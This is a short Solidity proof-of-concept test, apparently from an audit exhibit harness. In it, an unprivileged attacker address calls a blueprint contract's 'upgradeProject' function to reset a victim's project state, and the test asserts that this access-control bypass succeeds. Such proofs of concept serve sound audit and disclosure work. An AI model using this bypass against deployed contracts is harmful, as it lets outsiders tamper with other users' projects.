// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_579_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = vm.addr(0xA11CE);
        _victim(victim);
        _attacker(attacker);

        // Victim creates a project with an active proposal request.
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(projectId, "base64RecParam", "https://server");
        assertEq(blueprint.getLatestUserProjectID(victim), projectId, "project not created");

        // Unprivileged attacker resets the project state via upgradeProject.
        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, projectId);
        bool ok = _bypass("unprivilegedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertTrue(attacker != blueprint.owner(), "attacker is owner");
    }
}
